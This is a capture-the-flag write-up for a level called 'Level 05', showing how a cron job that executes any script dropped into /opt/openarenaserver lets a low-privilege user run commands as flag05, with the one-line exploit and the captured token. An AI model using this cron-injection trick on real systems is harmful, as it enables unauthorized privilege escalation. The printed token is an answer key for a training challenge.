# Level 05

### Enumeration

When we started the challenge, the shell greets us with a **You have a new mail** message,
this is a big hints on where we should start to check.
By looking at the `/var/mail/level05` file, we get the following crontab :

```sh
*/2 * * * * su -c "sh /usr/sbin/openarenaserver" - flag05
```

### Reverse

By reading the crontab, we can see that a program named `openarenaserver` is launched every _two minutes_.
Now if we look at the content of the `openarenaserver` program, we get :

```sh
#!/bin/sh

for i in /opt/openarenaserver/* ; do
 (ulimit -t 5; bash -x "$i")
 rm -f "$i"
done
```

How the program is working ?
The program read files from the `/opt/openarenaserver` folder and execute the file with the `flag05` user, interesting !
So we should be able to create a basic script that would run the `getflag` command and redirect the content to a file
that we are able to read with our `level05` user.

### Exploit

Now that we know how it's working and how to exploit it, let's write a simple script :

```sh
echo "getflag > /tmp/flag05" > /opt/openarenaserver/exploit
```

After waiting for _two minutes_, we can check the result in `/tmp/flag05`.

### Password

Check flag.Here is your token : viuaaale9huek52boumoomioc
